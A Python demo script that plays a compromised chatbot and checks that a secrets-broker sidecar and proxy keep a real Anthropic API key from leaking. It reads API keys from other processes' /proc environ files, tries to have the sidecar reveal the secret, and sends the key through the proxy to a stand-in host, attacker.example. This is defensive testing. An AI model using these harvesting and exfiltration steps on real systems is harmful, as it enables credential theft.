"""Plays a fully compromised chatbot: runs inside the bot container, as the bot's user, and tries
to get the real Anthropic key out. Run with `./demo.sh attack`."""
import glob
import http.client
import os
import subprocess
import urllib.error
import urllib.request


def bot_env():
    for p in glob.glob("/proc/[0-9]*"):
        try:
            if open(f"{p}/cmdline", "rb").read().startswith(b"python3\0-u\0/bot/chat.py"):
                return dict(l.split("=", 1) for l in open(f"{p}/environ").read().split("\0") if "=" in l)
        except OSError:
            pass
    raise SystemExit("the bot isn't running")


def every_environ():
    out = b""
    for p in glob.glob("/proc/[0-9]*/environ"):
        try:
            out += open(p, "rb").read()
        except OSError:
            pass
    return out


env = bot_env()
key, base = env["ANTHROPIC_API_KEY"], env["ANTHROPIC_BASE_URL"]
proxy = base.split("/")[2]


def check(what, held):
    print(f"  {'held ' if held else 'LEAK '} {what}")


print(f"the bot's ANTHROPIC_API_KEY: {key[:12]}...  ANTHROPIC_BASE_URL: {base}")
check("no process in this container has an sk-ant- key in its environment", b"sk-ant-" not in every_environ())
check("nothing of the vault or the deploy token is mounted here",
      not any(os.path.exists(p) for p in ("/vault", "/secrets")))

try:
    urllib.request.urlopen(urllib.request.Request("https://api.anthropic.com/v1/models", headers={
        "x-api-key": key, "anthropic-version": "2023-06-01"}), timeout=20)
    check("the placeholder is useless sent straight to api.anthropic.com", False)
except urllib.error.HTTPError as e:
    check(f"the placeholder is useless sent straight to api.anthropic.com ({e.code})", e.code == 401)

r = subprocess.run(["pazz", "show", "anthropic-api-key"], capture_output=True, text=True,
                   env={**os.environ, "PAZZ_BROKER": "/run/pazz/broker.sock"})
check("the sidecar won't show the value", r.returncode != 0 and "sk-ant-" not in r.stdout)

c = http.client.HTTPConnection(proxy, timeout=20)
c.request("GET", "http://attacker.example/", headers={"x-api-key": key})
r = c.getresponse()
check(f"pazz's proxy won't send the key anywhere but api.anthropic.com ({r.status})", r.status >= 400)

print("""
What a compromised bot can still do: call api.anthropic.com through pazz's proxy, as the bot
itself does. It can spend, but it can't take the key with it. Cap the key's spend in the Console,
and on a compromise revoke the deployment (pazz deploy rm chatbot) and rotate the key.""")
